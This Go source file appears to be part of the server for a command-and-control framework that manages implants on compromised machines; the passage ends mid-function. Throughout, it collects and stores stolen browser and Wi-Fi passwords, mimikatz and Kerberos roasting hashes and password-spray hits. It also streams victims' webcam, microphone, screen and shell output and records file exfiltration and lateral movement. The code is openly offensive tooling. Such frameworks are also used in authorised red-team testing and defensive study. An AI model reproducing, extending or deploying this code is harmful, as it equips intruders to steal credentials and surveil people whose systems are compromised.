package server

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"log/slog"
	"net"
	"strconv"
	"strings"
	"time"

	"github.com/r0si/sovereign/internal/db"
	"github.com/r0si/sovereign/internal/plugin"
	"github.com/r0si/sovereign/pkg/protocol"
	"gorm.io/gorm"
)

// ── Task result ingest ────────────────────────────────────────────────────

// vaultNoteError counts a vault crypto failure for observability. Callers use
// it alongside fail-closed handling (drop output, never store plaintext).
func (s *Server) vaultNoteError(op string, err error, taskID uint, agentID string) {
	if s.metrics != nil && s.metrics.VaultErrorsTotal != nil {
		s.metrics.VaultErrorsTotal.WithLabelValues(op).Inc()
	}
	slog.Error("Vault crypto failure", "op", op, "task_id", taskID, "agent_id", agentID, "err", err)
}

// encryptTaskFieldsOrBlank encrypts a task copy's Result/Error for storage.
// Fail-closed: on vault failure the output is dropped and replaced with a
// vault-error marker so secrets never land in the DB as plaintext.
// encryptTaskFieldsFn is the vault call behind encryptTaskFieldsOrBlank. It is a
// var so the fail-closed branch can be tested: InitLootEncryption deliberately
// never clears an existing key (stored loot must stay decryptable), so a test
// cannot make the real vault unavailable once the suite has initialised it.
var encryptTaskFieldsFn = func(task *db.Task) error { return task.EncryptTaskFields() }

func (s *Server) encryptTaskFieldsOrBlank(task *db.Task) error {
	if err := encryptTaskFieldsFn(task); err != nil {
		task.Result = ""
		task.Error = "vault encryption unavailable"
		s.vaultNoteError("encrypt-result", err, task.ID, task.AgentID)
		return err
	}
	return nil
}

// taskResultTailCap bounds the streaming tail persisted for a running task
// so a chatty long-running command cannot grow the DB without limit. The
// final result overwrites this wholesale on completion.
const taskResultTailCap = 64 << 10

// appendTaskResultTail appends one partial chunk to the task's stored output,
// keeping at most the last taskResultTailCap bytes.
func appendTaskResultTail(task *db.Task, chunk string) {
	combined := task.Result + chunk
	if len(combined) > taskResultTailCap {
		combined = combined[len(combined)-taskResultTailCap:]
	}
	task.Result = combined
}

// decodeTaskResult normalizes a beacon result for storage: base64 text
// outputs are decoded, while binary-carrying types (file transfers,
// media captures) keep their base64. Decoding binary JPEG/WAV into a Go
// string corrupts it at JSON marshal time (invalid UTF-8 becomes U+FFFD),
// so the console could never render webcam/mic captures otherwise.
// Pure so it stays unit-testable.
func decodeTaskResult(taskType, encoding, output string) string {
	if encoding == "base64" && output != "" {
		switch taskType {
		case "upload", "download", "webcam", "mic":
			return output
		}
		if decoded, err := base64.StdEncoding.DecodeString(output); err == nil {
			return string(decoded)
		}
	}
	return output
}

// applyStructuredTaskResult preserves the recon/collection side effects that
// used to be reachable only through forgeable operator callbacks. The caller
// has already authenticated the beacon, matched the task to its agent, claimed
// a live task and persisted the final result exactly once.
func (s *Server) applyStructuredTaskResult(agent db.Implant, task db.Task, r taskResult, now time.Time) {
	if task.Status != "completed" || r.Type != task.Type {
		return
	}
	switch task.Type {
	case "portscan":
		s.ingestPortscanResult(agent, task, now)
	case "browser_steal":
		s.ingestBrowserCredentialResult(agent, task)
	case "wifi_creds":
		s.ingestWifiCredentialResult(agent, task)
	case "lateral":
		s.ingestLateralHostResult(task, now)
	}
}

func formatPrivescStructuredResult(result string) string {
	trimmed := strings.TrimSpace(result)
	if !strings.HasPrefix(trimmed, "{") {
		return result
	}
	var fields map[string]json.RawMessage
	if err := json.Unmarshal([]byte(trimmed), &fields); err != nil {
		return result
	}
	if _, ok := fields["os"]; !ok {
		if _, vulns := fields["vulnerabilities"]; !vulns {
			if _, misconfigs := fields["misconfigurations"]; !misconfigs {
				if _, suggestions := fields["suggestions"]; !suggestions {
					return result
				}
			}
		}
	}
	var payload struct {
		OS              string `json:"os"`
		Vulnerabilities []struct {
			CVE         string `json:"cve"`
			Title       string `json:"title"`
			Description string `json:"description"`
			Severity    string `json:"severity"`
		} `json:"vulnerabilities"`
		Misconfigurations []struct {
			Title       string `json:"title"`
			Description string `json:"description"`
			Severity    string `json:"severity"`
		} `json:"misconfigurations"`
		Suggestions []string `json:"suggestions"`
	}
	if err := json.Unmarshal([]byte(trimmed), &payload); err != nil {
		return result
	}

	var out strings.Builder
	out.WriteString("=== Privilege Escalation Check Results ===\n\n")
	fmt.Fprintf(&out, "OS: %s\n\n", payload.OS)
	fmt.Fprintf(&out, "Found %d potential vulnerabilities:\n", len(payload.Vulnerabilities))
	for i, vuln := range payload.Vulnerabilities {
		fmt.Fprintf(&out, "%d. [%s] %s - %s (CVE: %s)\n", i+1, vuln.Severity, vuln.Title, vuln.Description, vuln.CVE)
	}
	fmt.Fprintf(&out, "\nFound %d misconfigurations:\n", len(payload.Misconfigurations))
	for i, misconfig := range payload.Misconfigurations {
		fmt.Fprintf(&out, "%d. [%s] %s - %s\n", i+1, misconfig.Severity, misconfig.Title, misconfig.Description)
	}
	out.WriteString("\nSuggestions:\n")
	for i, suggestion := range payload.Suggestions {
		fmt.Fprintf(&out, "%d. %s\n", i+1, suggestion)
	}
	return out.String()
}

func (s *Server) ingestPortscanResult(agent db.Implant, task db.Task, now time.Time) {
	protocolName := strings.ToLower(strings.TrimSpace(task.Shell))
	if protocolName != "udp" {
		protocolName = "tcp"
	}
	target := ""
	allowedTargets := make(map[string]struct{})
	if parts := strings.SplitN(task.Command, ":", 2); len(parts) == 2 {
		for _, candidate := range strings.Split(parts[0], ",") {
			candidate = strings.TrimSpace(candidate)
			if candidate != "" {
				allowedTargets[candidate] = struct{}{}
			}
		}
		if len(allowedTargets) == 1 {
			for candidate := range allowedTargets {
				target = candidate
			}
		}
	}

	var rows []db.ScanResult
	seen := make(map[string]struct{})
	addRow := func(targetIP string, port int, protocol, state string) {
		if port < 1 || port > 65535 || protocol == "" || state == "" {
			return
		}
		key := fmt.Sprintf("%s\x00%d\x00%s", targetIP, port, protocol)
		if _, ok := seen[key]; ok {
			return
		}
		seen[key] = struct{}{}
		rows = append(rows, db.ScanResult{
			AgentID: agent.ID, TaskID: task.ID, TargetIP: targetIP,
			Port: port, Protocol: protocol, State: state, CreatedAt: now,
		})
	}

	trimmed := strings.TrimSpace(task.Result)
	if strings.HasPrefix(trimmed, "{") || strings.HasPrefix(trimmed, "[") {
		var payload struct {
			Results []string `json:"results"`
		}
		if err := json.Unmarshal([]byte(trimmed), &payload); err != nil {
			var list []string
			if err := json.Unmarshal([]byte(trimmed), &list); err != nil {
				return
			}
			payload.Results = list
		}
		for _, raw := range payload.Results {
			parts := strings.Split(raw, ":")
			if len(parts) < 3 {
				continue
			}
			port, err := strconv.Atoi(strings.TrimSpace(parts[0]))
			if err != nil {
				continue
			}
			row := db.ScanResult{
				AgentID: agent.ID, TaskID: task.ID, TargetIP: target,
				Port: port, Protocol: strings.TrimSpace(parts[1]), State: strings.TrimSpace(parts[2]), CreatedAt: now,
			}
			if len(parts) > 3 {
				row.Service = parts[3]
			}
			if len(parts) > 4 {
				row.Version = parts[4]
			}
			if len(parts) > 5 {
				row.Banner = strings.Join(parts[5:], ":")
			}
			if row.Port < 1 || row.Port > 65535 || row.Protocol == "" || row.State == "" {
				continue
			}
			key := fmt.Sprintf("%s\x00%d\x00%s", row.TargetIP, row.Port, row.Protocol)
			if _, ok := seen[key]; ok {
				continue
			}
			seen[key] = struct{}{}
			rows = append(rows, row)
		}
	} else {
		for _, line := range strings.Split(task.Result, "\n") {
			fields := strings.Fields(strings.TrimSpace(line))
			if len(fields) < 2 {
				continue
			}
			host, portText, err := net.SplitHostPort(fields[0])
			if err != nil {
				continue
			}
			if _, ok := allowedTargets[host]; !ok {
				continue
			}
			port, err := strconv.Atoi(portText)
			if err != nil {
				continue
			}
			state := strings.ToLower(fields[1])
			if state != "open" && state != "closed" {
				continue
			}
			addRow(host, port, protocolName, state)
		}
	}
	if len(rows) == 0 {
		return
	}
	if err := s.db.CreateInBatches(rows, 500).Error; err != nil {
		slog.Error("Failed to persist beacon scan results", "agent_id", agent.ID, "task_id", task.ID, "error", err)
	}
}

func browserCredentialNotes(result string) []string {
	trimmed := strings.TrimSpace(result)
	if strings.HasPrefix(trimmed, "{") || strings.HasPrefix(trimmed, "[") {
		var payload struct {
			Credentials []string `json:"credentials"`
		}
		if err := json.Unmarshal([]byte(trimmed), &payload); err == nil && payload.Credentials != nil {
			return payload.Credentials
		}
		var list []string
		if err := json.Unmarshal([]byte(trimmed), &list); err == nil {
			return list
		}
		return nil
	}

	var notes []string
	var url, username, password string
	flush := func() {
		if url != "" && username != "" {
			notes = append(notes, strings.Join([]string{"browser", url, username, password, ""}, "|"))
		}
		url, username, password = "", "", ""
	}
	for _, line := range strings.Split(result, "\n") {
		trimmed := strings.TrimSpace(line)
		lower := strings.ToLower(trimmed)
		switch {
		case strings.HasPrefix(lower, "url:"):
			url = strings.TrimSpace(trimmed[len("url:"):])
		case strings.HasPrefix(lower, "user:"):
			username = strings.TrimSpace(trimmed[len("user:"):])
		case strings.HasPrefix(lower, "pass:"):
			password = strings.TrimSpace(trimmed[len("pass:"):])
		case trimmed == "---":
			flush()
		case strings.HasPrefix(lower, "browser|") && strings.Count(trimmed, "|") >= 3:
			notes = append(notes, trimmed)
		}
	}
	flush()
	return notes
}

func wifiCredentialPairs(result string) [][2]string {
	trimmed := strings.TrimSpace(result)
	if strings.HasPrefix(trimmed, "{") || strings.HasPrefix(trimmed, "[") {
		var payload struct {
			Networks []string `json:"networks"`
		}
		if err := json.Unmarshal([]byte(trimmed), &payload); err == nil && payload.Networks != nil {
			return parseWifiNetworkStrings(payload.Networks)
		}
		var list []string
		if err := json.Unmarshal([]byte(trimmed), &list); err == nil {
			return parseWifiNetworkStrings(list)
		}
		return nil
	}

	var pairs [][2]string
	var ssid string
	for _, line := range strings.Split(result, "\n") {
		trimmed := strings.TrimSpace(line)
		if strings.HasPrefix(trimmed, "--- Profile: ") && strings.HasSuffix(trimmed, " ---") {
			ssid = strings.TrimSpace(strings.TrimSuffix(strings.TrimPrefix(trimmed, "--- Profile: "), " ---"))
			continue
		}
		lower := strings.ToLower(trimmed)
		if ssid != "" && (strings.Contains(lower, "key content") || strings.Contains(trimmed, "关键内容")) {
			if separator := strings.IndexAny(trimmed, ":："); separator >= 0 {
				password := strings.TrimSpace(trimmed[separator+1:])
				if password != "" {
					pairs = append(pairs, [2]string{ssid, password})
				}
			}
			ssid = ""
			continue
		}
		if strings.Contains(trimmed, "[NetworkManager]") {
			if start := strings.Index(trimmed, "SSID:"); start >= 0 {
				rest := trimmed[start+len("SSID:"):]
				if separator := strings.Index(rest, ", PSK:"); separator >= 0 {
					ssid = strings.TrimSpace(rest[:separator])
					password := strings.TrimSpace(rest[separator+len(", PSK:"):])
					if ssid != "" && password != "" {
						pairs = append(pairs, [2]string{ssid, password})
					}
				}
			}
		}
	}
	return pairs
}

func parseWifiNetworkStrings(networks []string) [][2]string {
	pairs := make([][2]string, 0, len(networks))
	for _, network := range networks {
		parts := strings.SplitN(network, ":", 2)
		if len(parts) != 2 {
			continue
		}
		ssid := strings.TrimSpace(parts[0])
		if ssid == "" {
			continue
		}
		pairs = append(pairs, [2]string{ssid, strings.TrimSpace(parts[1])})
	}
	return pairs
}

func (s *Server) ingestBrowserCredentialResult(agent db.Implant, task db.Task) {
	entries := make([]db.CredentialEntry, 0)
	for _, note := range browserCredentialNotes(task.Result) {
		encrypted, err := encryptCredNotes(note)
		if err != nil {
			s.vaultNoteError("encrypt-browser-notes", err, task.ID, agent.ID)
			continue
		}
		entries = append(entries, db.CredentialEntry{
			AgentID: agent.ID, Source: "browser", Type: "cleartext",
			TaskID: task.ID, Notes: encrypted, TenantID: agent.TenantID,
		})
	}
	s.storeHarvestedCredentialEntries(agent.ID, task.ID, "browser", entries)
}

func (s *Server) ingestWifiCredentialResult(agent db.Implant, task db.Task) {
	entries := make([]db.CredentialEntry, 0)
	for _, pair := range wifiCredentialPairs(task.Result) {
		entries = append(entries, db.CredentialEntry{
			AgentID: agent.ID, Username: pair[0], Password: pair[1],
			Source: "wifi", Type: "cleartext", TaskID: task.ID, TenantID: agent.TenantID,
		})
	}
	s.storeHarvestedCredentialEntries(agent.ID, task.ID, "wifi", entries)
}

func (s *Server) storeHarvestedCredentialEntries(agentID string, taskID uint, source string, entries []db.CredentialEntry) int {
	if len(entries) == 0 {
		return 0
	}
	created := 0
	if err := s.db.Transaction(func(tx *gorm.DB) error {
		for i := range entries {
			// A nested transaction isolates a rejected row (for example a vault
			// crypto failure) without aborting the whole PostgreSQL transaction.
			if err := tx.Transaction(func(rowTx *gorm.DB) error {
				return rowTx.Create(&entries[i]).Error
			}); err != nil {
				slog.Warn("Harvested credential dropped", "source", source, "agent_id", agentID, "task_id", taskID, "error", err)
				continue
			}
			created++
		}
		return nil
	}); err != nil {
		slog.Warn("Harvested credential transaction aborted", "source", source, "agent_id", agentID, "task_id", taskID, "error", err)
	}
	return created
}

func (s *Server) ingestLateralHostResult(task db.Task, now time.Time) {
	command, _, err := taskWireArgs(task)
	if err != nil {
		slog.Error("Failed to resolve lateral result arguments", "task_id", task.ID, "error", err)
		return
	}
	method, target := canonicalLateralMethodTarget(command)
	if method == "" || target == "" {
		return
	}
	services, err := json.Marshal([]map[string]interface{}{{"method": method, "port": 0}})
	if err != nil {
		slog.Error("Failed to encode lateral host service", "task_id", task.ID, "error", err)
		return
	}
	host := db.NetworkHost{AgentID: task.AgentID, IP: target}
	if err := s.db.Where("agent_id = ? AND ip = ?", task.AgentID, target).
		Assign(db.NetworkHost{Services: string(services), LastSeen: now}).
		FirstOrCreate(&host, db.NetworkHost{AgentID: task.AgentID, IP: target}).Error; err != nil {
		slog.Error("Failed to persist lateral network host", "agent_id", task.AgentID, "task_id", task.ID, "error", err)
	}
}

// commitTaskResult is the single finality claim for generic task results. The
// complete encrypted result row moves from live to terminal in one conditional
// UPDATE; callers may release counters and emit side effects only when it wins.
func (s *Server) commitTaskResult(task *db.Task, storage db.Task, now time.Time) (bool, error) {
	res := s.withBusyRetryDB("result", func() *gorm.DB {
		return s.db.Model(&db.Task{}).
			Where("id = ? AND status IN ?", task.ID, []string{"pending", "running", "sent"}).
			Updates(map[string]interface{}{
				"status":          storage.Status,
				"result":          storage.Result,
				"error":           storage.Error,
				"progress":        storage.Progress,
				"total_bytes":     storage.TotalBytes,
				"transferred":     storage.Transferred,
				"last_result_id":  storage.LastResultID,
				"result_sha256":   storage.ResultSHA256,
				"result_mod_time": storage.ResultModTime,
				"acknowledged_at": storage.AcknowledgedAt,
				"updated_at":      now,
			})
	})
	if res.Error != nil {
		return false, res.Error
	}
	if res.RowsAffected == 0 {
		return false, nil
	}
	task.Status = storage.Status
	task.UpdatedAt = now
	return true, nil
}

// applyCompletedTaskResultEffects runs only after the final task row commits.
// Parsers, agent configuration and their events therefore cannot observe a
// result whose storage failed or lost a first-final-wins race.
func (s *Server) applyCompletedTaskResultEffects(agent db.Implant, task db.Task, r taskResult, now time.Time) {
	if task.Status != "completed" {
		return
	}
	uuid := task.AgentID
	// When set_sleep succeeds, update agent's current interval/jitter
	if r.Type == "set_sleep" && task.Status == "completed" {
		parts := strings.Split(task.Command, ",")
		sleepUpdates := map[string]interface{}{}
		if len(parts) >= 1 {
			if v, err := strconv.Atoi(strings.TrimSpace(parts[0])); err == nil && v >= 1 && v <= 86400 {
				sleepUpdates["current_interval"] = v
			}
		}
		if len(parts) >= 2 {
			if v, err := strconv.Atoi(strings.TrimSpace(parts[1])); err == nil && v >= 0 && v <= 100 {
				sleepUpdates["current_jitter"] = v
			}
		}
		if len(sleepUpdates) > 0 {
			if err := s.withBusyRetryDB("result", func() *gorm.DB {
				return s.db.Model(&db.Implant{}).Where("id = ?", uuid).Updates(sleepUpdates)
			}).Error; err != nil {
				slog.Error("Failed to update sleep settings on agent", "agent_id", uuid, "error", err)
			} else {
				s.broadcastAgentDataUpdate(uuid, sleepUpdates)
				// The operator-visible sleep values are part of the delivered
				// network config; refresh on this agent's next beacon.
				s.markNetworkConfigChanged()
			}
		}
	}

	// Auto-parse credential dump results into the vault
	if r.Type == "creds" && task.Status == "completed" && task.Result != "" {
		s.parseAndStoreCredentials(uuid, task.Result, task.ID)
		s.eventManager.Emit(Event{
			Type:      EventCredentialFound,
			AgentID:   uuid,
			AgentHost: agent.Hostname,
			AgentIP:   agent.IP,
			Timestamp: now,
			Data:      map[string]interface{}{"source": "creds_dump"},
		})
	}

	// Auto-parse mimikatz results into the credential vault
	if r.Type == "mimikatz" && task.Status == "completed" && task.Result != "" {
		s.parseAndStoreCredentials(uuid, task.Result, task.ID)
		s.eventManager.Emit(Event{
			Type:      EventCredentialFound,
			AgentID:   uuid,
			AgentHost: agent.Hostname,
			AgentIP:   agent.IP,
			Timestamp: now,
			Data:      map[string]interface{}{"source": "mimikatz"},
		})
	}

	// Auto-parse kerberoast TGS hashes into the credential vault
	if r.Type == "kerberoast" && task.Status == "completed" && task.Result != "" {
		s.parseAndStoreKerberoastResults(uuid, task.Result, task.ID)
		s.eventManager.Emit(Event{
			Type:      EventCredentialFound,
			AgentID:   uuid,
			AgentHost: agent.Hostname,
			AgentIP:   agent.IP,
			Timestamp: now,
			Data:      map[string]interface{}{"source": "kerberoast"},
		})
	}

	// Auto-parse asreproast hashes into the credential vault
	if r.Type == "asreproast" && task.Status == "completed" && task.Result != "" {
		s.parseAndStoreASREPRoastResults(uuid, task.Result, task.ID)
		s.eventManager.Emit(Event{
			Type:      EventCredentialFound,
			AgentID:   uuid,
			AgentHost: agent.Hostname,
			AgentIP:   agent.IP,
			Timestamp: now,
			Data:      map[string]interface{}{"source": "asreproast"},
		})
	}

	// Auto-ingest valid password spray hits into the credential vault
	if r.Type == "password_spray" && task.Status == "completed" && task.Result != "" {
		if stored := s.parseAndStorePasswordSprayResults(uuid, task, task.Result); stored > 0 {
			s.eventManager.Emit(Event{
				Type:      EventCredentialFound,
				AgentID:   uuid,
				AgentHost: agent.Hostname,
				AgentIP:   agent.IP,
				Timestamp: now,
				Data:      map[string]interface{}{"source": "password_spray", "count": stored},
			})
		}
	}

	// Confirm matching vault entries on successful credential checks
	if r.Type == "cred_check" && task.Status == "completed" && task.Result != "" {
		s.parseAndStoreCredCheckResult(uuid, task, task.Result)
	}

	if r.Type == "cookie_export" && task.Status == "completed" && task.Result != "" {
		s.ingestCookieExport(uuid, task.Result)
	}
	s.applyStructuredTaskResult(agent, task, r, now)
}

// afterTaskResultCommit contains the side effects shared by direct and relayed
// task results. It is called only after commitTaskResult wins the finality
// claim, so both transports release quota and notify consumers exactly once.
func (s *Server) afterTaskResultCommit(agent db.Implant, task *db.Task, r taskResult, now time.Time, resetChain bool) {
	uuid := task.AgentID
	s.decrementPendingTasks(uuid)
	if s.metrics != nil {
		s.metrics.TaskExecuteDuration.WithLabelValues(task.Type).Observe(now.Sub(task.CreatedAt).Seconds())
	}
	if resetChain {
		s.fileChains.reset(task.ID)
	}
	if task.CredentialID != nil {
		if action, result := credentialUsageForResult(task.Type, r.Error, r.Output); action != "" {
			_ = s.recordCredentialUsageOnce(*task, action, result, "")
		}
	}
	s.applyCompletedTaskResultEffects(agent, *task, r, now)
	if isLateralMovementTask(task.Type) {
		s.auditLateralTaskResult(*task)
	}

	// A read-only enumeration that failed is worth one more ask; anything
	// that changes state is not. The helper owns that distinction.
	if task.Status == "failed" {
		if retryID, created := s.maybeAutoRetryTask(task.ID, uuid, task.Type, task.Command, task.Shell,
			task.CreatedBy, task.RetryCount, task.TenantID); created {
			slog.Info("Automation: re-issued a failed read-only task",
				"task_id", task.ID, "retry_id", retryID, "type", task.Type)
		}
	}

	evtType := EventTaskComplete
	if task.Status == "failed" {
		evtType = EventTaskFail
	}
	if s.eventManager != nil {
		s.eventManager.Emit(Event{
			Type:      evtType,
			AgentID:   uuid,
			AgentHost: agent.Hostname,
			AgentIP:   agent.IP,
			TaskID:    task.ID,
			Timestamp: now,
			Data: map[string]interface{}{
				"type":    r.Type,
				"status":  task.Status,
				"command": task.Command,
			},
		})
	}

	if task.CallbackURL != "" && !task.CallbackSent {
		completed := *task
		s.runTaskWorker("task_callback", func() {
			s.executeTaskCallback(completed, uuid)
		})
	}
	if s.pluginManager != nil {
		completed := *task
		s.runTaskWorker("plugin_hook", func() {
			ctx, cancel := context.WithTimeout(s.ctx, PluginHookTimeout)
			defer cancel()
			if err := s.pluginManager.ExecuteHook(ctx, plugin.Event{
				Type:      plugin.EventTaskCompleted,
				Timestamp: now,
				AgentID:   uuid,
				Payload: map[string]interface{}{
					"task_id":   completed.ID,
					"task_type": completed.Type,
					"status":    completed.Status,
					"error":     completed.Error,
				},
			}); err != nil {
				slog.Warn("Hook errors on task_completed event", "agent_id", uuid, "task_id", completed.ID, "err", err)
			}
		})
	}
	if r.Error == "" && task.Result != "" {
		switch r.Type {
		case "token_steal", "token_make", "token_revert", "rev2self":
			completed := *task
			s.runTaskWorker("token_result", func() {
				s.processTokenResult(uuid, r.Type, completed.Result)
			})
		}
	}
}

// persistPartialTaskResult appends a plaintext tail in memory, encrypts the
// stored copy and conditionally updates only a live task. The caller keeps the
// plaintext task for broadcasts after a successful commit.
func (s *Server) persistPartialTaskResult(task *db.Task, r taskResult, now time.Time) (bool, error) {
	appendTaskResultTail(task, decodeTaskResult(r.Type, r.Encoding, r.Output))
	if r.ResultID != "" {
		task.LastResultID = r.ResultID
	}
	task.UpdatedAt = now
	storage := *task
	if err := s.encryptTaskFieldsOrBlank(&storage); err != nil {
		return false, err
	}
	res := s.withBusyRetryDB("result", func() *gorm.DB {
		return s.db.Model(&db.Task{}).
			Where("id = ? AND status IN ?", task.ID, []string{"pending", "running", "sent"}).
			Updates(map[string]interface{}{
				"result": storage.Result, "error": storage.Error,
				"last_result_id":  storage.LastResultID,
				"acknowledged_at": storage.AcknowledgedAt, "updated_at": now,
			})
	})
	if res.Error != nil {
		return false, res.Error
	}
	return res.RowsAffected == 1, nil
}

func (s *Server) processTaskResults(agent db.Implant, results []taskResult, uuid string, now time.Time) error {
	// Batch-load all referenced tasks
	taskIDs := make([]uint, 0, len(results))
	taskIDSet := make(map[uint]struct{})
	for _, r := range results {
		if r.TaskID > 0 {
			if _, ok := taskIDSet[r.TaskID]; !ok {
				taskIDs = append(taskIDs, r.TaskID)
				taskIDSet[r.TaskID] = struct{}{}
			}
		}
	}
	var loadedTasks []db.Task
	if len(taskIDs) > 0 {
		if err := s.db.Where("id IN ? AND agent_id = ?", taskIDs, strings.ToLower(uuid)).Limit(len(taskIDs)).Find(&loadedTasks).Error; err != nil {
			return fmt.Errorf("batch-load task results: %w", err)
		}
	}
	taskMap := make(map[uint]*db.Task, len(loadedTasks))
	for i := range loadedTasks {
		taskMap[loadedTasks[i].ID] = &loadedTasks[i]
	}

	var pendingAudit []auditEntry
	defer func() { s.LogAuditRecords(nil, pendingAudit) }()

	for _, r := range results {
		if s.isResultDuplicate(uuid, r) {
			slog.Debug("Duplicate task result dropped", "agent_id", uuid, "task_id", r.TaskID, "type", r.Type, "rid", r.ResultID)
			continue
		}
		// Per-task decryption fails closed: ciphertext and plaintext fallbacks
		// are never persisted or broadcast as a successful task result.
		if r.EncryptedWithTaskKey {
			key := ""
			if t, ok := taskMap[r.TaskID]; ok {
				key = t.TaskKey
			}
			if err := decryptTaskResultKey(key, &r); err != nil {
				return fmt.Errorf("decrypt task %d result: %w", r.TaskID, err)
			}
		}
		if r.Type == "screen_frame" && r.Output != "" {
			if s.IsScreenMonitoring(uuid) {
				s.BroadcastScreenshot(uuid, r.Output)
			}
			s.markResultCommitted(uuid, r)
			continue
		}
		if r.Type == protocol.TaskTypeShellOutput {
			shellID := strings.TrimSpace(r.Path)
			if shellID == "" || r.Output == "" {
				return fmt.Errorf("invalid shell output result for task %d", r.TaskID)
			}
			s.broadcastShellOutput(uuid, shellID, r.Output, r.Encoding)
			if s.eventManager != nil {
				s.eventManager.Emit(Event{
					Type: EventShellOutput, AgentID: uuid, AgentHost: agent.Hostname,
					AgentIP: agent.IP, AgentOS: agent.OS, TenantID: agent.TenantID,
					Timestamp: now,
					Data: map[string]interface{}{
						"shell_id": shellID, "data": r.Output, "encoding": r.Encoding,
					},
				})
			}
			s.markResultCommitted(uuid, r)
			continue
		}
		if r.Type == "screen_stream_error" {
			errorMessage := strings.TrimSpace(r.Error)
			if errorMessage == "" {
				errorMessage = strings.TrimSpace(r.Output)
			}
			if errorMessage == "" {
				errorMessage = "screen stream stopped unexpectedly"
			}
			slog.Warn("Screen stream stopped on agent", "agent_id", uuid, "error", errorMessage)
			s.BroadcastScreenMonitorError(uuid, errorMessage)
			s.markResultCommitted(uuid, r)
			continue
		}
		if r.Type == "screen_trigger" && r.Output != "" {
			if err := s.writeScreenshotFile(s.rawDataDir(), uuid, r.TaskID, r.Output); err != nil {
				return fmt.Errorf("persist screen trigger %d: %w", r.TaskID, err)
			}
			s.BroadcastScreenshot(uuid, r.Output)
			s.markResultCommitted(uuid, r)
			continue
		}

		errMessage := truncateString(r.Error, 100)
		if r.Type == protocol.TaskTypeFileScan && errMessage != "" {
			errMessage = "[file_scan error details withheld]"
		}
		slog.Info("Processing task result", "task_id", r.TaskID, "type", r.Type, "has_output", r.Output != "", "has_error", r.Error != "", "error_message", errMessage)

		task, ok := taskMap[r.TaskID]
		if !ok {
			return fmt.Errorf("task %d not found for agent %s", r.TaskID, uuid)
		}
		// Finality guard (P6): a cancelled task is terminal. The agent may have
		// run the command before the abort reached it; its result must not
		// resurrect the task row. The pending slot was already released by
		// whoever cancelled the task (cancel endpoint / kill-switch disarm) —
		// decrementing here double-counted the release.
		if task.Status == "cancelled" {
			// Keep the task cancelled, but preserve what the agent actually
			// reported: the abort may have lost the race with the command.
			s.captureLateResult(task, r, uuid, now)
			s.markResultCommitted(uuid, r)
			continue
		}
		// Durable idempotency (P8): the agent reseeds results with the same rid
		// after a dropped frame, so an exact rid that was already applied must
		// not be applied a second time (this check survives server restarts,
		// unlike the in-memory dedup cache).
		if r.ResultID != "" && task.LastResultID == r.ResultID && (task.Status == "completed" || task.Status == "failed") {
			slog.Debug("Duplicate task result dropped (durable)", "agent_id", uuid, "task_id", r.TaskID, "rid", r.ResultID)
			s.markResultCommitted(uuid, r)
			continue
		}
		if task.AcknowledgedAt == nil {
			acknowledgedAt := now
			task.AcknowledgedAt = &acknowledgedAt
		}

		// Streaming progress chunk: grow the stored output tail and keep the
		// task in "running". The final (non-partial) result overwrites the
		// value wholesale and runs the normal finalisation path below.
		if r.Partial {
			// Terminal-state guard: a late/retried partial chunk (fresh rid,
			// reordered delivery) must not clobber the FINAL output of an
			// already-finalised task — that destroyed e.g. completed creds
			// dumps with a 64KB tail. Only live tasks accept tails.
			switch task.Status {
			case "pending", "running", "sent":
			default:
				slog.Debug("Partial chunk dropped: task already finalised", "agent_id", uuid, "task_id", r.TaskID, "status", task.Status)
				s.markResultCommitted(uuid, r)
				continue
			}
			committed, err := s.persistPartialTaskResult(task, r, now)
			if err != nil {
				return fmt.Errorf("persist partial task %d result: %w", r.TaskID, err)
			}
			if !committed {
				s.markResultCommitted(uuid, r)
				continue
			}
			s.markResultCommitted(uuid, r)
			s.broadcastTaskUpdate(uuid, *task)
			continue
		}

		// A result for a row that can no longer be claimed must not be staged or
		// written: a replayed chunk would otherwise have side effects before the
		// finality claim below discovered the task was already terminal.
		switch task.Status {
		case "pending", "running", "sent":
		default:
			slog.Debug("Result for non-live task dropped", "agent_id", uuid, "task_id", r.TaskID, "status", task.Status)
			s.markResultCommitted(uuid, r)
			continue
		}

		// Durable transfer sessions commit their bytes, ledger, session offset
		// and task finality in one locked pass. Skipping the generic file-chunk
		// path matters: a paused/cancelled session must never stage bytes via
		// the legacy exfil writer just because its task row is still live.
		if task.TransferID != nil && (task.Type == "upload" || task.Type == "download") {
			handled, terr := s.commitTransferChunk(agent, r, task, now)
			if handled {
				if terr != nil {
					if errors.Is(terr, errTransferStale) {
						s.markResultCommitted(uuid, r)
						continue
					}
					return fmt.Errorf("commit transfer chunk for task %d: %w", task.ID, terr)
				}
				if s.eventManager != nil {
					evtType := EventTaskComplete
					if task.Status == "failed" {
						evtType = EventTaskFail
					}
					s.eventManager.Emit(Event{
						Type: evtType, AgentID: uuid, AgentHost: agent.Hostname, AgentIP: agent.IP,
						TaskID: task.ID, Timestamp: now, TenantID: agent.TenantID,
						Data: map[string]interface{}{"type": task.Type, "status": task.Status, "command": "file_transfer"},
					})
				}
				s.markResultCommitted(uuid, r)
				continue
			}
		}
		// Chunked screenshots: stage each part under the capture task id and
		// keep the task running. The server cannot render a capture that only
		// exists as chunks, so completing on the first chunk was a lie.
		if r.Type == "screenshot_chunk" && (task.Type == "screenshot" || task.Type == "screenshot_window") {
			data, derr := base64.StdEncoding.DecodeString(r.Output)
			if derr != nil {
				return fmt.Errorf("decode screenshot chunk for task %d: %w", task.ID, derr)
			}
			if serr := s.stageScreenshotChunk(uuid, task.ID, int(r.Offset), int(r.Size), data); serr != nil {
				return fmt.Errorf("stage screenshot chunk for task %d: %w", task.ID, serr)
			}
			s.markResultCommitted(uuid, r)
			continue
		}

		// The implant signals a multi-chunk capture with this marker. Only the
		// assembled image may take the screenshot path; an incomplete set is a
		// failed task, not a completed one with no image.
		if (r.Type == "screenshot" || r.Type == "screenshot_window") && r.Output == "screenshot_chunked" {
			image, ok := s.takeAssembledScreenshot(task.ID)
			if !ok {
				s.dropScreenshotChunks(task.ID)
				r.Error = "screenshot chunks incomplete"
				r.Output = ""
			} else {
				r.Output = base64.StdEncoding.EncodeToString(image)
				r.Encoding = "base64"
				r.Size = int64(len(image))
			}
		}

		// File chunks are written before the terminal-state claim: a completed
		// upload/download chunk must mean the bytes are on disk. The old order
		// marked the task completed (and broadcast it) first, then recorded a
		// local write failure only in the result text.
		fileChunkHandled := false
		var fileChunkErr error
		switch {
		case r.Type == "upload" && r.Output != "":
			fileChunkHandled = true
